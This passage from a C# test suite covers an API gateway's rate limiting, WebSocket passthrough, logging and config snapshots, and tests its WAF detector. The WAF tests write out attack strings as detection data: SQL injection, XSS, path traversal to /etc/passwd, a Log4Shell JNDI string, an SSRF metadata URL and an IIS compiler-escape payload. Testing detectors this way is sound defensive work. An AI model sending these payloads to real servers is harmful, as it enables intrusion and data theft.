        var second = state.Acquire(System.Net.IPAddress.Parse("10.1.2.3"));
        Check(first.Allowed, "同 IP 首次请求应放行");
        Check(!second.Allowed, "同 IP 第二次请求应被限流（说明命中同一桶，而非每请求新建）");

        var otherIp = state.Acquire(System.Net.IPAddress.Parse("10.1.2.4"));
        Check(otherIp.Allowed, "不同 IP 必须各自独立分桶");

        // 字符串重载保留（管理端/测试/外部调用）：解析同一 IP 也要落到同一个桶
        Check(!state.Acquire("10.1.2.3").Allowed, "字符串重载应解析到同一桶");
        Equal("1", state.LimitHeader, "X-Rate-Limit-Limit 用预格式化常量值");

        // 长稳观测点：分桶数必须能从 /metrics 读出来，否则 soak 里看不到"只涨不降"
        var metrics = new GatewayMetrics(new MetricsOptions(), null, null, state);
        Equal(2, state.BucketCount, "两个不同 IP 应产生两个桶");
        Check(metrics.RenderPrometheus().Contains("gateway_ratelimit_buckets 2", StringComparison.Ordinal),
            "应输出 gateway_ratelimit_buckets 仪表");
        return Task.CompletedTask;
    }

    /// <summary>
    /// WebSocket 升级请求（GET + Connection: Upgrade + Upgrade: websocket）在 101 之后响应体
    /// 变成双向字节流，任何中间件用 MemoryStream/GZipStream 接管它都会让隧道立刻失效。
    /// 单测里没有 IHttpWebSocketFeature，正好覆盖各中间件"按 Upgrade 头兜底"的分支。
    /// </summary>
    private static async Task TestUpgradeRequestsAreNotIntercepted()
    {
        static DefaultHttpContext NewUpgradeContext()
        {
            var context = NewContext("/api/ws");
            context.Request.Headers["Connection"] = "Upgrade";
            context.Request.Headers["Upgrade"] = "websocket";
            return context;
        }

        var payload = new Byte[8192];

        // 1) 压缩：阈值设成 1 字节，普通请求必然被接管；升级请求必须原样直通。
        var compressedContext = NewUpgradeContext();
        compressedContext.Response.ContentType = JsonContentType;
        var compressStream = compressedContext.Response.Body;
        var compression = new ThresholdResponseCompressionMiddleware(
            c => c.Response.Body.WriteAsync(payload.AsMemory()).AsTask(),
            new CompressionOptions { MinimumBodyBytes = 1 });
        await compression.Invoke(compressedContext);
        Check(ReferenceEquals(compressStream, compressedContext.Response.Body), "升级请求不应替换响应体（压缩会破坏双向流）");
        Check(!compressedContext.Response.Headers.ContainsKey("Content-Encoding"), "升级请求不应被压缩");
        Equal(payload.Length, (Int32)((MemoryStream)compressStream).Length, "升级响应的字节应原样落到目标流");

        // 2) 重试：GET 本来是可重试方法，但升级请求不可重放（帧序列有状态），必须零缓冲直通。
        var retrySink = new MemoryStream();
        var retryContext = new DefaultHttpContext();
        retryContext.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(retrySink));
        retryContext.Request.Method = "GET";
        retryContext.Request.Headers["Connection"] = "Upgrade";
        retryContext.Request.Headers["Upgrade"] = "websocket";
        retryContext.Response.StatusCode = StatusCodes.Status101SwitchingProtocols;
        var retry = new RetryMiddleware(async c =>
        {
            await c.Response.Body.WriteAsync(payload.AsMemory());
            await c.Response.Body.FlushAsync();
        }, new RetryOptions { Enabled = true, MaxRetries = 3 });
        await retry.Invoke(retryContext);
        Equal(payload.Length, (Int32)retrySink.Length, "升级响应的字节应立刻到达目标流（不被重试缓冲）");

        // 3) 日志：即便显式开启响应体记录，也不能接管升级请求的响应体。
        try
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;

            var logContext = NewUpgradeContext();
            logContext.Response.ContentType = JsonContentType;
            var logStream = logContext.Response.Body;
            var logging = new ProxyLoggingMiddleware(
                c => c.Response.Body.WriteAsync(payload.AsMemory()).AsTask(),
                new ProxyLoggingOptions { Enabled = true, LogRequestBody = true, LogResponseBody = true });
            await logging.Invoke(logContext);
            Check(ReferenceEquals(logStream, logContext.Response.Body), "日志不应为升级请求接管响应体");
            Equal(payload.Length, (Int32)((MemoryStream)logStream).Length, "升级响应的字节应原样透传");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }
    }

    private static Task TestProxyLoggingDefaults()    {
        var options = new ProxyLoggingOptions();
        Check(!options.LogRequestBody, "请求体日志必须默认关闭（每请求一次全量拷贝 + 敏感数据落盘）");
        Check(!options.LogResponseBody, "响应体日志必须默认关闭（会 MemoryStream 接管 Response.Body）");
        Check(!options.LogRequestHeaders, "请求头日志必须默认关闭");
        Equal(true, options.Enabled, "代理日志本身仍应默认开启（只记元数据）");
        return Task.CompletedTask;
    }

    /// <summary>
    /// 回归：网关自有日志必须真的进入 Microsoft.Extensions.Logging 管道。
    /// 历史问题：XTrace 自成一体、不读 Logging 配置，于是"配置写 Warning、日志照旧按 Info 全量输出"，
    /// 压测里表现为每请求白拼一整行再扔掉（约 20% 吞吐）。本用例钉死三件事：
    /// 级别双向映射、category 固定为 Gateway、异常按对象传递（否则堆栈丢失）。
    /// </summary>
    private static Task TestLoggingAdapter()
    {
        // 1) 级别双向映射：任何一边漏一个级别，日志就会在某一档"凭空消失"
        Equal(MsLogLevel.Warning, XTraceLoggerAdapter.ToMicrosoft(NewLife.Log.LogLevel.Warn), "Warn 应映射为 Warning");
        Equal(MsLogLevel.Trace, XTraceLoggerAdapter.ToMicrosoft(NewLife.Log.LogLevel.All), "All 应映射为 Trace");
        Equal(MsLogLevel.None, XTraceLoggerAdapter.ToMicrosoft(NewLife.Log.LogLevel.Off), "Off 应映射为 None");
        Equal(NewLife.Log.LogLevel.Info, XTraceLoggerAdapter.FromMicrosoft(MsLogLevel.Information), "Information 应映射为 Info");
        Equal(NewLife.Log.LogLevel.Fatal, XTraceLoggerAdapter.FromMicrosoft(MsLogLevel.Critical), "Critical 应映射为 Fatal");
        Equal(NewLife.Log.LogLevel.Off, XTraceLoggerAdapter.FromMicrosoft(MsLogLevel.None), "None 应映射为 Off");

        var sink = new CapturingLoggerFactory();
        var adapter = new XTraceLoggerAdapter(sink);
        try
        {
            NewLife.Log.XTrace.Log = adapter;

            // 版本横幅每进程只写一次，先触发掉再清空，否则它会混进下面的断言
            NewLife.Log.XTrace.WriteLine(String.Empty);
            sink.Entries.Clear();

            Equal(XTraceLoggerAdapter.DefaultCategory, adapter.Category, "网关日志必须落在 Gateway 这个 category 下");
            Equal("Gateway", sink.LastCategory, "CreateLogger 应使用默认 category");

            // 2) Info：正常透传，消息原样（不走 String.Format，JSON 花括号不受影响）
            adapter.Level = NewLife.Log.LogLevel.Info;
            NewLife.Log.XTrace.WriteLine("{\"path\":\"/api/echo\",\"code\":0}");
            Equal(1, sink.Entries.Count, "Info 应写一条");
            Equal(MsLogLevel.Information, sink.Entries[0].Level, "Info 应映射为 Information");
            Equal("{\"path\":\"/api/echo\",\"code\":0}", sink.Entries[0].Message, "含花括号的消息不应被当占位符");

            // 3) 闸门在 NewLife 侧：Warn 及以上才放行，Info 连拼串都不该发生
            adapter.Level = NewLife.Log.LogLevel.Warn;
            NewLife.Log.XTrace.WriteLine("dropped");
            Equal(1, sink.Entries.Count, "Warn 级别下 Info 不应写出");

            NewLife.Log.XTrace.WriteException(new InvalidOperationException("boom"));
            Equal(2, sink.Entries.Count, "异常应按 Error 写出");
            Equal(MsLogLevel.Error, sink.Entries[1].Level, "WriteException 应落在 Error");
            Check(sink.Entries[1].Exception is InvalidOperationException, "异常必须按对象传递，否则堆栈丢失");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }

        return Task.CompletedTask;
    }

    /// <summary>级别被过滤时，ProxyLogging 必须零成本透传：不建计时器、不接管响应流。</summary>
    private static async Task TestProxyLoggingLevelShortCircuit()
    {
        var adapter = new XTraceLoggerAdapter(new CapturingLoggerFactory());
        try
        {
            NewLife.Log.XTrace.Log = adapter;

            var probe = typeof(ProxyLoggingMiddleware)
                .GetMethod("IsInfoEnabled", System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Static)!;

            adapter.Level = NewLife.Log.LogLevel.Warn;
            Equal(false, (bool)probe.Invoke(null, null)!, "Warn 级别下不应认为 Info 会输出");

            var nextCalled = 0;
            var middleware = new ProxyLoggingMiddleware(_ => { nextCalled++; return Task.CompletedTask; },
                new ProxyLoggingOptions { Enabled = true });
            var context = new DefaultHttpContext();
            var body = context.Response.Body;
            await middleware.Invoke(context);
            Equal(1, nextCalled, "短路也必须调用下游");
            Equal(body, context.Response.Body, "短路不应接管响应流");

            adapter.Level = NewLife.Log.LogLevel.Info;
            Equal(true, (bool)probe.Invoke(null, null)!, "Information 级别下应认为 Info 会输出");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }
    }

    /// <summary>
    /// 文件 provider：日志统一进 ILoggerFactory 之后，默认 provider 只有 Console/Debug，
    /// 服务与 IIS 场景会一条日志都留不下。这个用例确认转发链路（级别映射 + category 前缀）没断。
    /// </summary>
    private static Task TestFileLoggerProvider()
    {
        var sink = new CapturingNewLifeLog();
        var provider = new NewLifeFileLoggerProvider(sink, owns: false);
        var logger = provider.CreateLogger("Yarp");

        logger.Log(MsLogLevel.Information, default, "hello", null, static (s, _) => s);
        logger.Log(MsLogLevel.Critical, default, "fatal", null, static (s, _) => s);

        Equal(2, sink.Entries.Count, "两条日志都应落盘");
        Equal(NewLife.Log.LogLevel.Info, sink.Entries[0].Level, "Information 应映射为 Info");
        Equal("[Yarp] hello", sink.Entries[0].Message, "应带 category 前缀，便于区分网关与框架日志");
        Equal(NewLife.Log.LogLevel.Fatal, sink.Entries[1].Level, "Critical 应映射为 Fatal");

        // 异常必须原文进文件（否则排障时只剩一句 message）
        var ex = new InvalidOperationException("boom");
        logger.Log(MsLogLevel.Error, default, "failed", ex, static (s, _) => s);
        Check(sink.Entries[2].Message.Contains("boom") && sink.Entries[2].Message.Contains("InvalidOperationException"), "异常类型与消息都必须落盘");

        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ 小工具
    /// <summary>生成一张自签名证书（含私钥），用于证书解析测试，不写入系统证书存储。</summary>
    private static X509Certificate2 NewSelfSigned(String commonName, DateTimeOffset? notBefore = null, DateTimeOffset? notAfter = null)
    {
        using var rsa = RSA.Create(2048);
        var request = new CertificateRequest("CN=" + commonName, rsa, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        return request.CreateSelfSigned(
            notBefore ?? DateTimeOffset.UtcNow.AddDays(-1),
            notAfter ?? DateTimeOffset.UtcNow.AddDays(365));
    }

    private static String AssertThrows(Action action)
    {
        try
        {
            action();
        }
        catch (Exception ex)
        {
            return ex.Message;
        }
        throw new InvalidOperationException("期望抛出异常，但调用成功返回了");
    }

    private static List<string> AllHosts(JsonElement routes)
    {
        var list = new List<string>();
        foreach (var r in routes.EnumerateObject())
        {
            if (r.Value.GetProperty("Match").TryGetProperty("Hosts", out var hosts))
            {
                foreach (var h in hosts.EnumerateArray()) list.Add(h.GetString()!);
            }
        }
        return list;
    }

    private static string NewTempDir()
    {
        var dir = Path.Combine(Path.GetTempPath(), "gw-conv-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        return dir;
    }

    private static void TryDelete(string dir)
    {
        try { Directory.Delete(dir, recursive: true); } catch { /* 测试清理失败不影响结论 */ }
    }

    /// <summary>测试用日志工厂：记录每次写入的 category / 级别 / 消息 / 异常。</summary>
    private sealed class CapturingLoggerFactory : ILoggerFactory
    {
        public List<LogEntry> Entries { get; } = new();

        /// <summary>最近一次 CreateLogger 的 category。</summary>
        public String LastCategory { get; private set; } = String.Empty;

        public ILogger CreateLogger(String categoryName)
        {
            LastCategory = categoryName;
            return new CapturingLogger(this, categoryName);
        }

        public void AddProvider(ILoggerProvider provider) { }

        public void Dispose() { }

        private void Add(String category, MsLogLevel level, String message, Exception? ex) =>
            Entries.Add(new LogEntry(category, level, message, ex));

        public sealed record LogEntry(String Category, MsLogLevel Level, String Message, Exception? Exception);

        private sealed class CapturingLogger : ILogger
        {
            private readonly CapturingLoggerFactory _owner;
            private readonly String _category;

            public CapturingLogger(CapturingLoggerFactory owner, String category)
            {
                _owner = owner;
                _category = category;
            }

            IDisposable? ILogger.BeginScope<TState>(TState state) => null;

            public Boolean IsEnabled(MsLogLevel logLevel) => true;

            public void Log<TState>(MsLogLevel logLevel, EventId eventId, TState state,
                Exception? exception, Func<TState, Exception?, String> formatter) =>
                _owner.Add(_category, logLevel, formatter(state, exception), exception);
        }
    }

    private static Task TestConfigSnapshotStore()
    {
        var root = Path.Combine(Path.GetTempPath(), "gw-snap-test-" + Guid.NewGuid().ToString("N"));
        System.IO.Directory.CreateDirectory(root);
        try
        {
            var configPath = Path.Combine(root, "appsettings.json");
            var v1 = "{\"Gateway\":{\"RateLimit\":{\"PerMinute\":100}}}";
            var v2 = "{\"Gateway\":{\"RateLimit\":{\"PerMinute\":200}}}";
            var v3 = "{\"Gateway\":{\"RateLimit\":{\"PerMinute\":300}}}";
            File.WriteAllText(configPath, v1);

            var store = new ConfigSnapshotStore(configPath, new ConfigAuditOptions
            {
                Enabled = true,
                Directory = root,
                MaxSnapshots = 3,
                MaxAuditEntries = 20,
                MaxDiffLines = 10
            });

            // 1) 初始化留基线快照
            store.Initialize(v1);
            Check(store.ListSnapshots().Count == 1, "初始化应留 1 份基线快照");

            // 2) 提交 v2：归档的必须是上一版 v1，而不是磁盘上的新内容
            store.RecordChange(v2, "manual", "unit-test");
            Check(store.ListSnapshots().Count == 2, "提交新版本后应有 2 份快照");
            var latest = store.ListSnapshots().OrderByDescending(s => s.CreatedAtUtc).First();
            Check(store.TryReadSnapshot(latest.Id, out var archived, out var readErr),
                "最新快照应可读（id=" + latest.Id + ", err=" + (readErr ?? "null") + "）");
            Check(archived == v1, "快照必须归档上一版已生效配置，而非磁盘上的新版本");

            // 3) 审计落盘且含 diff
            var audit = store.ReadAudit(10);
            Check(audit.Count >= 1, "审计应至少有 1 条");
            Check(audit[0].Action == "reload" && audit[0].Diff.Length > 0,
                "审计应记录 reload 与 diff 行");

            // 4) 篡改快照内容 → SHA 校验必须拒绝
            var tampered = Path.Combine(root, latest.Id);
            File.WriteAllText(tampered, v3);
            Check(!store.TryReadSnapshot(latest.Id, out _, out var err) && err!.Contains("SHA"),
                "内容被篡改的快照必须被 SHA 校验拒绝");

            // 5) 容量硬上限：连续提交后快照数不得超过 MaxSnapshots
            for (var i = 0; i < 8; i++)
            {
                store.RecordChange(v1 + i, "file-watch", "unit-test");
            }
            Check(store.ListSnapshots().Count <= 3, "快照数量必须受 MaxSnapshots 硬上限约束");
            Check(store.ReadAudit(200).Count <= 20, "审计行数必须受 MaxAuditEntries 硬上限约束");

            // 6) 路径穿越防护
            Check(!store.TryReadSnapshot("../appsettings.json", out _, out _),
                "快照 Id 必须拒绝路径穿越");
        }
        finally
        {
            try { System.IO.Directory.Delete(root, recursive: true); } catch { /* 清理失败不影响断言 */ }
        }
        return Task.CompletedTask;
    }

    private static Task TestWafDetector()
    {
        // SQL 注入：组合式特征命中
        var sql = WafDetector.Detect("/api?q=1%27%20union%20select%20password%20from%20users");
        Check(sql is not null && sql.Category == "SQL注入", "URL 中的 union select 应命中 SQL注入");

        // XSS
        var xss = WafDetector.Detect("/search?q=%3Cscript%3Ealert(1)%3C/script%3E");
        Check(xss is not null && xss.Category == "XSS", "解码后的 script 标签应命中 XSS");

        // 扫描器 UA（curl / 浏览器不应命中，这是误报边界的关键）
        Check(WafDetector.Detect("/", userAgent: "sqlmap/1.5")?.Category == "扫描器", "sqlmap UA 应命中扫描器");
        Check(WafDetector.Detect("/", userAgent: "Mozilla/5.0 (Windows NT 10.0) Chrome/120") is null,
            "普通浏览器 UA 不应误报");
        Check(WafDetector.Detect("/", userAgent: "curl/8.0") is null, "curl 不应误报（API 调用常见）");

        // 蜜罐路径
        Check(WafDetector.Detect("/.env")?.Category == "蜜罐探测", ".env 应命中蜜罐探测");
        Check(WafDetector.Detect("/api/orders") is null, "正常业务路径不应误报");

        // 路径遍历：单级是记录级、多级是拦截级
        var traversal = WafDetector.Detect("/files/../../etc/passwd");
        Check(traversal is not null && traversal.Category == "路径遍历", "多级 ../ 应命中路径遍历");
        Check(traversal!.Level == 2, "多级 ../ 应为拦截级 Level 2");

        // 双重编码绕过：%252e%252e 解码两次后命中
        Check(WafDetector.Detect("/f?id=%252e%252e%252f%252e%252e%252fetc%252fpasswd") is not null,
            "双重编码的路径遍历应被二次解码检出");

        // 协议异常：空字节
        Check(WafDetector.Detect("/api?q=%00")?.Category == "协议异常", "空字节应命中协议异常");

        // Log4Shell / SSRF / 反序列化
        Check(WafDetector.Detect("/x", body: "${jndi:ldap://evil/x}")?.Category == "Log4j", "jndi 注入应命中 Log4j");
        Check(WafDetector.Detect("/proxy?url=http://169.254.169.254/latest/meta-data/")?.Category == "SSRF",
            "云元数据地址应命中 SSRF");

        // NemesIIS（CVE-2026-142748）：编译器逃逸对（弯引号 + ,1) + 行分隔符）
        // Searchlight 公开利用链形态，含 .aspx 锚点，必须优先归因为 NemesIIS 而非"危险后缀"
        var nemesiis = WafDetector.Detect(
            "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New/default.aspx/");
        Check(nemesiis is not null && nemesiis.Category == "NemesIIS" && nemesiis.Pattern == "编译器逃逸对",
            "NemesIIS 编译器逃逸对应优先命中并正确归因");
        Check(nemesiis!.Level == 2, "NemesIIS 命中应为拦截级 Level 2");

        // 解码后的原始字符形态（U+2029 变体）
        Check(WafDetector.Detect("/x?q=\u201D,1)\u2029Shared Sub New")?.Category == "NemesIIS",
            "原始字符形态的编译器逃逸对应命中");

        // %u 编码变体：Uri 解码不处理 %uXXXX，特征需直接覆盖字面量
        Check(WafDetector.Detect("/x?q=%u201d,1)%u2028")?.Category == "NemesIIS",
            "%u 编码的逃逸字符应命中");

        // WinSxS 锚点探测（扫描器枚举阶段，无 .aspx 也无逃逸对）
        Check(WafDetector.Detect(
            "/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_x/")?.Category == "NemesIIS",
            "WinSxS aspnet_webadmin 锚点探测应命中");

        // 误报边界：中文弯引号只作搜索关键词（无 ,1) 逃逸链与行分隔符）不应命中
        Check(WafDetector.Detect("/search?q=%E2%80%9C%E4%BA%91%E6%9C%8D%E5%8A%A1%E2%80%9D") is null,
            "普通中文弯引号搜索不应误报为 NemesIIS");

        // 三点穿越（NemesIIS Gadget A 的通用形态）：记录级路径遍历
        var dots = WafDetector.Detect("/a.../b");
        Check(dots is not null && dots.Category == "路径遍历" && dots.Pattern == "三点穿越" && dots.Level == 1,
            "三点穿越应命中为记录级路径遍历");

        // 误报边界：正常 JSON 请求体不应命中
        Check(WafDetector.Detect("/api", body: "{\"name\":\"张三\",\"age\":30}") is null,
            "普通业务 JSON 不应误报");

        // 命中片段必须截断，避免超长内容进日志
        var longSnippet = WafDetector.Detect("/x?q=" + new string('a', 500) + "<script>alert(1)");
        Check(longSnippet is not null && longSnippet.Snippet.Length <= 100, "命中片段应截断到 100 字符");

        return Task.CompletedTask;
    }

    private static async Task TestWafMiddleware()
    {
        // --- 默认关闭：请求应直通 ---
        var (ctxOff, callsOff) = await RunWafAsync(new WafOptions { Enabled = false }, "/api?q=<script>x</script>");
        Equal(1, callsOff, "WAF 关闭时中间件不应短路");
        Equal(200, ctxOff.Response.StatusCode, "WAF 关闭时请求应放行");

        // --- 观察模式：命中但放行 ---
        var (ctxObserve, callsObserve) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 1 }, "/api?q=<script>x</script>");
        Equal(1, callsObserve, "观察模式命中后仍应调用下游");
        Equal(200, ctxObserve.Response.StatusCode, "观察模式不应拦截");

        // --- 拦截模式：命中即 403，下游不被调用 ---
        var (ctxBlock, callsBlock) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/api?q=1%27%20union%20select%20x%20from%20users");
        Equal(0, callsBlock, "拦截模式命中后不应调用下游");
        Equal(403, ctxBlock.Response.StatusCode, "拦截模式应返回 403");

        // --- 豁免路径：默认 /metrics 不检测 ---
        var (ctxExempt, callsExempt) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/metrics?q=<script>x</script>");
        Equal(1, callsExempt, "豁免路径不应触发检测");

        // --- 自定义豁免 UA ---
        var optionsExemptUa = new WafOptions
        {
            Enabled = true, Mode = 2,
            ExemptUserAgents = new[] { "my-scanner-*" }
        };
        var (ctxUa, callsUa) = await RunWafAsync(optionsExemptUa, "/api?q=1' union select x from y", "my-scanner-prod");
        Equal(1, callsUa, "豁免 UA 应跳过检测");

        // --- 扫描器 UA 拦截 ---
        var (ctxScanner, callsScanner) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/api", "sqlmap/1.5");
        Equal(0, callsScanner, "扫描器 UA 应被拦截");
        Equal(403, ctxScanner.Response.StatusCode, "扫描器应返回 403");

        // --- ScanBody 关闭时请求体不被读取，且 position 复位供下游读取 ---
        var bodyCtx = NewContext("/api", "POST");
        bodyCtx.Request.Body = new MemoryStream(System.Text.Encoding.UTF8.GetBytes("{\"q\":\"<script>x</script>\"}"));
        bodyCtx.Request.ContentType = "application/json";
        var state = new WafState(new WafOptions { Mode = 2 });
        var metrics = new GatewayMetrics(new MetricsOptions());
        var bodyCalls = 0;
        var bodyMw = new WafMiddleware(_ => { bodyCalls++; return Task.CompletedTask; },
            new WafOptions { Enabled = true, Mode = 2, ScanBody = false }, state, metrics);
        await bodyMw.Invoke(bodyCtx);
        Equal(1, bodyCalls, "ScanBody 关闭时带攻击特征 JSON 体应放行");
        Equal(0L, metrics.WafBlockedTotal, "ScanBody 关闭时不应因请求体拦截");

        // --- ScanBody 开启：命中请求体并拦截，同时请求体位置复位 ---
        var bodyCtx2 = NewContext("/api", "POST");
        bodyCtx2.Request.Body = new MemoryStream(System.Text.Encoding.UTF8.GetBytes("{\"q\":\"<script>x</script>\"}"));
        bodyCtx2.Request.ContentType = "application/json";
        var bodyCalls2 = 0;
        var bodyMw2 = new WafMiddleware(_ => { bodyCalls2++; return Task.CompletedTask; },
            new WafOptions { Enabled = true, Mode = 2, ScanBody = true }, state, metrics);
        await bodyMw2.Invoke(bodyCtx2);
        Equal(0, bodyCalls2, "ScanBody 开启时请求体命中应拦截");
        Equal(403, bodyCtx2.Response.StatusCode, "请求体命中应返回 403");

        // --- 自动封禁：同 IP 连续攻击达阈值后，即使正常请求也被拒 ---
        var autoOptions = new WafOptions
        {
            Enabled = true, Mode = 3,
            AutoBlockTimes = 2, AutoBlockWindowSeconds = 60, AutoBlockDurationSeconds = 60
        };
        var autoState = new WafState(autoOptions);
        var autoMetrics = new GatewayMetrics(new MetricsOptions());
        var autoCalls = 0;
        var autoMw = new WafMiddleware(_ => { autoCalls++; return Task.CompletedTask; },
            autoOptions, autoState, autoMetrics);
        var ip = IPAddress.Parse("10.9.8.7");
        for (var i = 0; i < 2; i++)
        {
            var c = NewContext("/api?q=<script>x</script>");
            c.Connection.RemoteIpAddress = ip;
            await autoMw.Invoke(c);
        }
        Check(autoState.IsBlocked(ip), "连续两次攻击后该 IP 应被自动封禁");
        var normalCtx = NewContext("/api?q=hello");
        normalCtx.Connection.RemoteIpAddress = ip;
        await autoMw.Invoke(normalCtx);
        Equal(403, normalCtx.Response.StatusCode, "封禁期内正常请求也应被拒");
        Check(autoMetrics.WafBlockedTotal >= 3, "自动封禁拦截计数应累计");

        // --- 指标：按类别计数可用 ---
        Check(autoMetrics.WafDetectedTotal >= 2, "WAF 命中应按类别累计指标");
    }

    private static async Task<(DefaultHttpContext Context, int DownstreamCalls)> RunWafAsync(
        WafOptions options, string path, string userAgent = "")
    {
        // 真实 HTTP 中 Path 与 QueryString 分离，测试也按此构造，否则豁免路径会被查询串污染。
        var q = path.IndexOf('?');
        var ctx = NewContext(q >= 0 ? path[..q] : path);
        if (q >= 0) ctx.Request.QueryString = new QueryString(path[q..]);
        if (!string.IsNullOrEmpty(userAgent)) ctx.Request.Headers.UserAgent = userAgent;
        var state = new WafState(options);
        var metrics = new GatewayMetrics(new MetricsOptions());
        var calls = 0;
        var mw = new WafMiddleware(_ => { calls++; return Task.CompletedTask; }, options, state, metrics);
        await mw.Invoke(ctx);
        return (ctx, calls);
    }

    /// <summary>测试用 NewLife 日志：只记录，不落盘。</summary>
    private sealed class CapturingNewLifeLog : NewLife.Log.ILog
    {
        public List<(NewLife.Log.LogLevel Level, String Message)> Entries { get; } = new();

        public Boolean Enable { get; set; } = true;

        public NewLife.Log.LogLevel Level { get; set; } = NewLife.Log.LogLevel.All;

        public void Write(NewLife.Log.LogLevel level, String format, params Object?[] args) =>
            Entries.Add((level, String.Format(format, args ?? Array.Empty<Object?>())));

        public void Debug(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Debug, format, args);
        public void Info(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Info, format, args);
        public void Warn(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Warn, format, args);
        public void Error(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Error, format, args);
        public void Fatal(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Fatal, format, args);
    }
}
